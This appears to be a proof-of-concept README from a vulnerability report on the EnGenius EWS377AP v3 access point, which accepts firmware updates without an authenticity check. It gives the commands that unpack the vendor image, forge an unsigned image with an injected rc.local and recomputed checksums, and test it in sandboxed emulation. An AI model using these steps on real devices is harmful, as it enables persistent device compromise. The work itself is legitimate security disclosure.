# PoC — EnGenius EWS377AP v3, B07-16 (firmware update without authenticity check)

All scripts need only Python 3 (stdlib) plus the conda tools on the Tsinghua server
(`export PATH=$HOME/.conda/envs/iotverify/bin:$PATH`: ubireader_extract_images, unsquashfs, mksquashfs), `qemu-arm`,
`qemu-system-arm`, `bwrap`, `unshare`, `curl`. Run them from a scratch directory; nothing touches the firmware file.

## 1. Unpack the vendor image

```sh
cp <downloads>/EWS377APv3-v3.9.3.2_c1.9.51.bin sample.fw
python3 poc/senaofw.py decode sample.fw payload.bin      # Senao header + XOR keystream -> FIT; verifies the plain MD5
python3 poc/senaofw.py fit payload.bin                   # lists the FIT images and their only integrity value (hash@1 crc32)
python3 - <<'EOF'                                       # split the FIT data blobs (inline "data" properties)
import sys; sys.path.insert(0, 'poc'); import senaofw
d = open('payload.bin', 'rb').read()
for node, inf in senaofw.fit_images(d).items():
    if 'data' in inf:
        off, n = inf['data']; open(node.split('/')[-1].split('-')[0] + '.bin', 'wb').write(d[off:off + n])
EOF
ubireader_extract_images -o volumes ubi.bin             # volumes/ubi.bin/img-*_vol-{kernel,ubi_rootfs,rootfs_data}.ubifs
unsquashfs -no-xattrs -d rootfs volumes/ubi.bin/*_vol-ubi_rootfs.ubifs
```

## 2. Build an attacker image (host tools only, no secret needed)

```sh
python3 poc/forge_unsigned_fw.py --orig sample.fw --payload payload.bin --ubi ubi.bin \
    --vol volumes/ubi.bin/*_vol-ubi_rootfs.ubifs --rootfs rootfs --work <scratch> --out <outdir>
# -> <outdir>/EWS377APv3-PoC-unsigned.bin   (rootfs + injected /etc/rc.local, recomputed crc32 + MD5, re-wrapped)
# -> <outdir>/EWS377APv3-PoC-corrupted.bin  (same image, 1 flipped byte, stale MD5: negative control)
python3 poc/poc_verify.py <vendor.bin> <outdir>/EWS377APv3-PoC-unsigned.bin <scratch.sqsh>
```

## 3. Vendor tools under qemu-user (Level 2)

```sh
bash poc/level2_header_check.sh <rootfs> <dir with vendor.bin as EWS377APv3-v3.9.3.2_c1.9.51.bin + the two PoC images> <scratch>
```

## 4. Full-system run (Level 1)

```sh
# <work> holds rootfs/ and the original SquashFS volume; QEMU + fake firmware server run in a loopback-only netns
bash poc/emu/run_poc.sh <out> <work> volumes/ubi.bin/*_vol-ubi_rootfs.ubifs <vendor.bin> <PoC.bin> <PoC-corrupted.bin>
```

`run_vm_poc.py` builds the initramfs (`mkramfs.py`: vendor rootfs unchanged + `/lab/{entry,observe,poc}.sh`), boots
`qemu-system-arm -M virt` with the Debian armmp kernel, serves `/ews/lastfwlist` and `/ews/download.php` on
127.0.0.1 and waits for the guest transcript. `guest_poc.sh` runs inside the device after its normal boot and uploads
its transcript to the fake server (`poc.log`). The device never flashes anything: `/sbin/sysupgrade` is called with `--test`.

Recorded outputs of the report: `../emulation_evidence/poc_fullsystem/`, `../emulation_evidence/poc_level2/`,
`../emulation_evidence/poc_host/`.
